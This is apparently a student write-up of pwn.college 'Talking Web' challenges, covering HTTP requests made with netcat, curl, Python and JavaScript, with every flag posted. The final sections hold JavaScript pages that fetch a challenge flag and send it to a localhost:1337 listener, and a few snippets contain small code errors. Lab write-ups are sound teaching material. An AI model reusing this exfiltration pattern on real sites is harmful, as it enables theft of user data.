## Your First HTTP Request
In this level wee need to start a server in the GUI desktop.\
For starting that we need to use the command /challenge/server\
And we will get a url and we need to copy and past it in a browser in the GUI\
And i got my flag
### The flag is pwn.college{MsZ98CIx_WQDuu8daGdjTnlTP0K.0lMxgDNxwCMwQjN0IzW}

## Reading Flask
In this level we need to get a path so that we can find the flag.\
After starting the server using /challenge/server i used the same command in the same web browser \
The i got the next path as **"\submit"** i have added it to the stranded path and i got my flag.
### The flag is pwn.college{MjMmzhe91JNPaKbdr2dEMKASH2t.01MxgDNxwCMwQjN0IzW}

## Commented Data
In this level we need to use the same method as in the previous levels but,\
But here the flag is hidden in a comment in the source code \
Here i used the developer options and got the flag
### The flag is pwn.college{wTGzsFRwGHuPhhNxoPO26peO47T.0FNxgDNxwCMwQjN0IzW}

## HTTP Meta Data
In this level we need to find the flag hidden in the headers location\
For that wee need to go to the network options in the developer tools and i got the flag.
### The flag is pwn.college{41fHbGtywTz03PpbxUbZZWbXbKu.0VNxgDNxwCMwQjN0IzW}

## HTTP Netcat
In this we need to send a GET request to the local host and get our flag\
For that we can use nc or netcat command to make connection to the local host and can send a request\
First i used the **ip a** command to get the ip address of the localhost and then i used nc command to 
Send a GET request that is **nc -v 127.0.0.1 80** Then i sent the request\
```
GET / HTTP/1.1
Host: http://challenge.localhost/
```
And i got my flag
### The flag is pwn.college{cEDM2GSScY_p1680NwveVT0YT3Z.QX5YjMzwCMwQjN0IzW}

## HTTP Paths (netcat)
In this level we need to use the same method as the before level but we need\
To send the request to a different path which we can get in the /challenge/server in the browser\
The modified get request is 
```
GET /task HTTP/1.1
Host: challenge.localhost
```
And i got my flag
### The flag is pwn.college{4MocK_lalP8J0mD5qaXEy0urJwi.QX1cjMzwCMwQjN0IzW}

## HTTP Curl
In this level we need to send a get request using curl which is default attribute of curl command\
But before that we need to get the specified path to send the get request, we can get that path \
By checking the source code of /challenge/server and i got my path **/mission** and then 
I used the command **curl http://challenge.localhost/mission** to get the flag
### The flag is pwn.college{gMfVIE8DgrRBoK_zeOqFsrYSbjq.QX0cjMzwCMwQjN0IzW}

## HTTP Python
In this level we need to send the same get request but using python\
Here i used requests library to send the get request and .text to print the text which we get\
First i wrote some code in a python 
The code is :
```
import requests

url = "http://challenge.localhost/qualify

response = requests.get(url)

print(response.text)
```
Here .get will send the get request and .text will give all the\
Text lines present the response received by that get request.
### The flag is pwn.college{YF_OOWLWiNbOiUAqgiWj4PaJ1XM.QX2cjMzwCMwQjN0IzW}

## HTTP Host header Python
In this level we need to change a header using python and we need to send it as a get request\
First we need to find the path from the source code of /challenge/server not only that \
But also we will also get the information about the changes we need to do in the header\
That is **app.config["SERVER_NAME"] = "net-force.nl:80"** which means i need to change the host to\
**net-force.nl** and we need to do that using python the code i used here is :
```
import requests

response = requests.get(
    "http://challenge.localhost/mission",
    headers={"Host": "net-force.nl:80"}
)

print(response.text)
```
Here **requests.get** command will overwrite the host header and \
After running the python file i got the flag
### The flag is pwn.college{o7HmCzP8f_eu6xydj85BA7c3xq8.QXzcjMzwCMwQjN0IzW}

## HTTP Host Header curl
In this level we need to do the same thing as of the above level but\
We need to use the curl command for to give the get request\
The command i gave is **curl --header "Host:sadservers.com:80" http://challenge.localhost/entry** 
### The flag is pwn.college{g0rsGIAkDxOyMiU6CJcTpbf-he4.QXxcjMzwCMwQjN0IzW}

## HTTP Host Header Netcat
In this level we need to do the same thing as in the above level but \
Using Netcat nc command first i checked the source code for the path and the header i need to change\
Then i found the path as **/check** and **host = flaws.cloud** and i used the nc command to connect\
And given the request as and got the flag
```
GET /check HTTP/1.1
Host: flaws.cloud
```
### The flag is pwn.college{suCEXIdCTu283YZMi9Q1vtJ_P7s.QXycjMzwCMwQjN0IzW}

## URL Encoading
In this level we are given a path with spaces in between the words we need to make the path url\
And get the flag we can use nc command to send a get request and we can use %20 in the place of a blank or space\
Since %20 is the hexa decimal value of a space and first i checked the source code and fond the path which\
Contains a space and copied it and i have used **nc challenge.localhost 80** to start the connection\
And given the get request that is and i got the flag
```
GET /submission%20verify%20meet HTTP/1.1
Host: challenge.localhost
```
### The flag is pwn.college{EnY_3fy0yZJ_XCmt7EG_mhqtOSR.QX5cjMzwCMwQjN0IzW}

## HTTP GET Parameters
In this level we need to add a parameter in the get request \
First i checked the source code and got the file path /gate and \
We need to add a parameter using ? char and using nc \
First i used **nc challenge.localhost 80** and i added the get request:
```
GET /gate?unlock=pwgklefy HTTP/1.1
Host: challenge.localhost

```
### The flag is pwn.college{4xhwjjBvXhxYBG4BZrRHkUmFmTf.QXwgjMzwCMwQjN0IzW}

## Multiple HTTP parameters Netcat
In this level we need to use the same method as before level but we need to use 3 parameters\
Here we need to use & char to add more than 1 parameter, The code i used here is 
```
GET /progress?access_code=sfjezaue&security_token=kzvmodkx&token=afiepgey HTTP/1.1
Host: challenge.localhost
Connection: close
```
### The flag is pwn.college{cIZzlfD78X1Qu_8fvb-KpRc57wa.QX0gjMzwCMwQjN0IzW}

## Multiple HTTP parameters Curl
In this level we need to use the method but by using curl command 
The command i used is 
```
curl 'http://challenge.localhost/hack?pass=fjawumxb&security_token=yaanpzkj&security=xufooqmp'
```
Here we use the same method as in the above level by using ? and &\
And by using this command i got my flag.
### The flag is pwn.college{cxBQhGN9tibtaDrek_wK3rZbKVq.QXzgjMzwCMwQjN0IzW}

## HTTP Forms
In this we are given a form and by entering a correct string we can get the flag\
for this level i used the command **cat /challege/server** and checked it and found\
the correct input string as **qclffozo** and after that i got the flag.
### The flag is pwn.college{ASW7p0it0BejVNPYS6vMT5xumft.0lNxgDNxwCMwQjN0IzW}

## HTTP Forms (curl)
In this challenge we need to send a POST request using the **CURL** method\
First i checked the parameters and found out it as **solution** and the correct \
required string as **yjivelfj** then the command i have used in the terminal is\
```
curl -X POST http://challenge.localhost/fulfill \ -d "yjivelfj"
```
Here in this command -X is used for specifying the request method and -d for\
sending the data to the form and we used key value pair method. And i got \
the flag
### The flag is pwn.college{wSQiOco1sBrZXxn9OVv8K6PZDxS.QX2gjMzwCMwQjN0IzW}

## HTTP Forms (netcat)
In this level we need to send POST request using the netcat method\
For that i have used the command nc challenge.localhost 80 to connect\
And the request i wrote is :
```
POST /meet HTTP/1.1
Host: challenge.localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

flag=jgqwxaqg
```
Here Content-Type will tell the application layer that the method is \
POST and take it in the form of encoded data and i got the response : 
```
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.10
Date: Fri, 04 Dec 2026 13:20:15 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 224
Connection: close

        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>pwn.college{oAj-b-5SOEQUaFsz_THD-PfTO1E.QX3gjMzwCMwQjN0IzW}</p>
        </body>
        </html>
```
### The flag is pwn.college{oAj-b-5SOEQUaFsz_THD-PfTO1E.QX3gjMzwCMwQjN0IzW}


## HTTP Forms (Python)
In this level we need to give the POST request using python requests library\
For that we need to write a script and run the script, The script i wrote is:
```
import requests

url="http://challenge.localhost/trial"

data = {
	"auth_key":"ohpwhcfd"
}


response = requests.post(url,data=data)

print(response.status_code)
print(response.text)

```
Here the function requests.post(url,data=data) will send a POST request to \
the url mentioned above and the data is used to post the data. And after \
running the file i got the flag.
### The flag is pwn.college{YClpIF7_vKbHRldg1DB37xJ9vri.QX4gjMzwCMwQjN0IzW}

## HTTP Forms without forms
In this level when we open the website there is no form, so we need to create\
a form and redirect its action to the local host with the post method \
the html script i used here is :
```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
    <form action="http://challenge.localhost/progress" method="post">
        <input type="text" name="secure_key" value="cfezlwph">
        <button type="submit">submit</button>
    </form>
</body>
</html>

```
And after opening this on the browser and by clicking the submit button i got the flag
### The flag is pwn.college{guAfzrDSeOBQt8u4sNQk1ndTkjN.01NxgDNxwCMwQjN0IzW}

## Multiple Form Fields (curl)
In this level we need to send multiple Form inputs using curl the command 
i used here is:
```
curl -d "keycode=lheciolu"  -d "credential=wzbgnnid" -d "solution=mrvjqgil" http://challenge.localhost/trial
```
For this command the output i got is:
```
        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>pwn.college{YBfaFbSVFvXq8vV4FVbNf1FDoNP.QX5gjMzwCMwQjN0IzW}</p>
        </body>
        </html>
```
### The flag is pwn.college{YBfaFbSVFvXq8vV4FVbNf1FDoNP.QX5gjMzwCMwQjN0IzW}

## Multiple Form Fields (netcat)
We need to do the same thing as the before level but using netcat\
So after connecting using the command **nc challenge.localhost 80** and \
I have given the request as below :
```
POST /gate HTTP/1.1
Host: challenge.localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 76
Connection: close

solution=abpcaljk&challenge_key=fstwoxqp&auth_token=algmffdg&verify=zcvhmfbc
```
And this is the response i got: 
```
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.10
Date: Fri, 04 Dec 2026 16:11:02 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 224
Connection: close


        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>pwn.college{UsoXtBbGFSr65PilWFmyGKWtfn8.QXwkjMzwCMwQjN0IzW}</p>
        </body>
        </html>
```
### The flag is pwn.college{UsoXtBbGFSr65PilWFmyGKWtfn8.QXwkjMzwCMwQjN0IzW}

## HTTP Redirects (netcat)
In this level the challenge is to find where the redirection is taking to\
For this we need to use nc command and give a simple get request and it will \
show you the next redirected page details that is the command i used is \
nc challenge.localhost 80 and the request i gave is:
```
Get / HTTP/1.1
Host: challenge.localhost    
Connection: close
```
And the response i got is:
```
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.10
Date: Fri, 04 Dec 2026 17:27:41 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 223
Location: /ZCyPAiVa-evaluate
Connection: close

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/ZCyPAiVa-evaluate">/ZCyPAiVa-evaluate</a>. If not, click the link.
```
And from this we will know that the next redirection is to **/ZCyPAiVa-evaluate** \
And for the flag we need to send a simple get request to this website the \
request i gave is:
```
GET /ZCyPAiVa-evaluate HTTP/1.1
Host: challenge.localhost
Connection: close
```
And the response i got is, and from this i got the flag.
```
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.10
Date: Fri, 04 Dec 2026 17:31:28 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 224
Connection: close


        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>pwn.college{UTsC-BUP0YSITsjOwRJWm2nrdBU.QX5kjMzwCMwQjN0IzW}</p>
        </body>
        </html>
```
### The flag is pwn.college{UTsC-BUP0YSITsjOwRJWm2nrdBU.QX5kjMzwCMwQjN0IzW}

## HTTP Redirects (Curl)
In this Level we need to perform the same task as the previous level but\
we need to use the curl command that is **curl http://challenge.localhost** and \
From this we will know the next website where it redirects
```
<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/jsiHUrGk-qualify">/jsiHUrGk-qualify</a>. If not, click the link.
```
That is **/jsiHUrGk-qualify** and by modifying the command a little \
That is : **curl http://challenge.localhost/jsiHUrGk-qualify**
The response i got is:
~~~
        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>pwn.college{82hOXzFe4N4ymdzLGKSafeo5rip.QX4kjMzwCMwQjN0IzW}</p>
        </body>
        </html>
~~~
And we will get the flag
### The flag is pwn.college{82hOXzFe4N4ymdzLGKSafeo5rip.QX4kjMzwCMwQjN0IzW}

## HTTP Redirects (python)
This level also follows the same procedure but we need to use python to do\
By using python we can get the both the redirected page details and flag \
with one script The script i used here is:
```
import requests

url="http://challenge.localhost"

response = requests.get(url)

print(response.status_code)
print(response.text)

```
The response i got back is 
```
200

        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>pwn.college{0WtSEKzfOqUbXWpUHYVVbSfA1Am.QXwAzMzwCMwQjN0IzW}</p>
        </body>
        </html>

```
### The flag is pwn.college{0WtSEKzfOqUbXWpUHYVVbSfA1Am.QXwAzMzwCMwQjN0IzW}

## HTTP Cookies (curl)
In this level the challenge is to request the server and we need to send \
the required cookie value and get the password, First i used the command\
**curl -i http://challenge.localhost** for the cookie value, the response 
i got is:
```
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.10
Date: Sat, 05 Dec 2026 04:59:04 GMT
Content-Length: 189
Location: /
Set-Cookie: cookie=1be3a1f44da195945808497eebfef48e; Path=/
Server: pwn.college
Connection: close

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link.
```
Clearly we can see the cookie and its value, then i used the command\
**curl -b "cookie=1be3a1f44da195945808497eebfef48e" http://challenge.localhost** and\
got the flag as the responce
### The flag is pwn.college{kEorIwrGD_48C5WksYbm8612KS4.QXxAzMzwCMwQjN0IzW}

## HTTP Cookies (netcat)
Here we need to do the same thing as the previous level but by using netcat\
For that i used the command **nc challenge.localhost 80** to connect, then
```
GET / HTTP/1.1
Host: challenge.localhost
Connection: close
```
And the response included the cookie value:
```
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.10
Date: Sat, 05 Dec 2026 05:09:13 GMT
Content-Length: 189
Location: /
Set-Cookie: cookie=4af3ce393c5befe63cf0d558f13c65fe; Path=/
Server: pwn.college
Connection: close

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link.
```
And after that i used the same command as before and added the cookie value \
for getting the flag that is:
```
GET / HTTP/1.1
Host: challenge.localhost
Cookie: cookie=4af3ce393c5befe63cf0d558f13c65fe
Connection: close
```
### The flag is pwn.college{IgJR6W5UaHobF00I6EKZeWZMqMX.QXyAzMzwCMwQjN0IzW}


## HTTP Cookies (python)
In this level we need to send the cookie value using Python \
For that the first to get the value of the cookie i used the code:\
```
import requests

url="http://challenge.localhost"

response = requests.get(url)

print(response.status_code)
print(response.text)
```
But after running it i directly got the flag because Python's requests \
library automatically handles the HTTP communication for you, whereas \
with Netcat (nc), and curl we should manually construct the HTTP request.
### The flag is pwn.college{YG0mS_y0suKJH_Jou3oQdxnCMRX.QXzAzMzwCMwQjN0IzW}


## Server State (Python)
In this level we need to make more than 1 state-full requests using python\
For this we can use the same script as before level as we know python request\
library handles itself and make requests and i got the flag.
### The flag is pwn.college{E4GQ7VnuTjuQ0vGeRgv0-U-akoM.QX2AzMzwCMwQjN0IzW}

## Listening Web
In this level we need to built a serer and listen and get the flag\
for that first we need to copy any of the starting levels server code and\
modify it that is port no from 80 to 1337 and host name from challenge.localhost \
to localhost and if we run the script the server will start, the code i used is:
```
#!/opt/pwn.college/python

import flask
import os

app = flask.Flask(__name__)


@app.route("/", methods=["GET"])
def challenge():
    if "Firefox" not in flask.request.headers.get("User-Agent"):
        flask.abort(400, "You are using an incorrect client to access this resource!")

    return f"""
        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>{open("/flag").read().strip()}</p>
        </body>
        </html>
    """


app.secret_key = os.urandom(8)
app.run("localhost", 1337)
```
then we need to run the command /challenge/client to start the client service\
then we need to open **http://localhost:1337/** and need to listen in the terminal\
and we will get the flag.
### The flag is pwn.college{A7imTDT4XbLfT1RBY69jwTM8HNn.0VOzgDNxwCMwQjN0IzW}

## Speaking redirects 

### Challenge objective
Build a webserver using python that redirects a user from your client server\
listening on port no 1337 to the original challenge server end point

We need three terminals one for `/challenge/server` one for hosting the\
redirection and the third one for `/challenge/client`

The end point : `/complete`

```
from flask import Flask, redirect

app = Flask(__name__)

@app.route("/")
def home():
    return redirect("http://challenge.localhost/complete")

app.run("localhost", 1337)

```


### The flag is pwn.college{0Xvnvq6QWe9fd-zTksiyBVSBCxm.0FM0gDNxwCMwQjN0IzW}


## JavaScript Redirects
In this level we need to write a simple java script code to \
redirect to other page for that i used the code 
```
<!DOCTYPE html>
<html>
<head>
    <title>JavaScript Redirect</title>
</head>
<body>

<script>
    window.location = "http://challenge.localhost/access";
</script>

</body>
</html>
```
after saving it in the location `/home/hacker/public_html/` as solve.html\
i ran the command `/challenge/server` and `/challenge/client` and i got the flag
### The flag is pwn.college{0IrxlHNlE160OhtUXhIHYgOqu00.0VNxATNxwiM3UDNwIzW}

## Including JavaScript

In this level we need a access the `flag` from `/challenge/server` \
For that we need to first retrieve it to our website and ex filtrate it \
For that i have used the code 

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
    <script src="http://challenge.localhost/submit"></script>
    <script>window.location = "http://localhost:1337/?flag=" + flag;</script>
</body>
</html>
```
and i saved this code in the path `~/public_html/solve.html` and ran the command\
`python3 -m http.server 1337` this will start serving the website and after that\
in another terminal i started /challenge/client and i got the flag \

### The flag is pwn.college{YU-F7kcKTdAGYxz2CwKkA6pYO0J.0lNxATNxwCMwQjN0IzW}

## HTTP (Javascript)
In this level we need to send a simple get request to the local host using `fetch`\
function and retrive it and print it for that i have used the code
```
<!DOCTYPE html>
<html>
<head>
    <title>JavaScript Redirect</title>
</head>
<body>

<script>
fetch("http://challenge.localhost/submission")
    .then(response => response.text())
    .then(flag => {
        window.location = "http://localhost:1337/?flag=" + flag;
});
</script>

</body>
</html>
```
and after checking the log i got the flag

### The flag is pwn.college{MtOH7wj5ha7FQ9OoBkwUFteObKk.01NxATNxwiM3UDNwIzW}

## HTTP Get Parameters (Javascript)

In this level we need to send a get request live previous level also we need\
to send some parametes with the request. For that i used the code
```
<!DOCTYPE html>
<html>
<head>
    <title>JavaScript Redirect</title>
</head>
<body>

<script>
const params = new URLSearchParams({
  auth: "zgpgzbsh",
  auth_token: "frmnnodt",
  pass: "paizyrnq"
});
fetch("http://challenge.localhost/authenticate?" + params )
    .then(response => response.text())
    .then(flag => {
        window.location = "http://localhost:1337/?flag=" + flag;
});
</script>

</body>
</html>
```
And after checking the log i got the flag

### The flag is pwn.college{MhCrwO-b-hUy5RYUHUU5KuGDlnQ.0FOxATNxwiM3UDNwIzW}

## HTTP Forms (Javascript)

In this level we need to send a post request with parameters using fetch \
for that i used the code 
```
<!DOCTYPE html>
<html>
<head>
    <title>POST Exfiltration</title>
</head>
<body>

<script>
fetch("http://challenge.localhost/entry", {
  method: "POST",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  body: new URLSearchParams({
    flag: "tregqyex",
    access: "fojfmulq",
    auth_pass: "ebwuwylj"
  })
})
  .then(response => response.text())
  .then(realFlag => {
    window.location = "http://localhost:1337/?flag=" + realFlag;
  });
</script>

</body>
</html>
```

### The flag is pwn.college{M08f3bb4CzcWaBSo_igBPRXu8u0.0VOxATNxwiM3UDNwIzW}
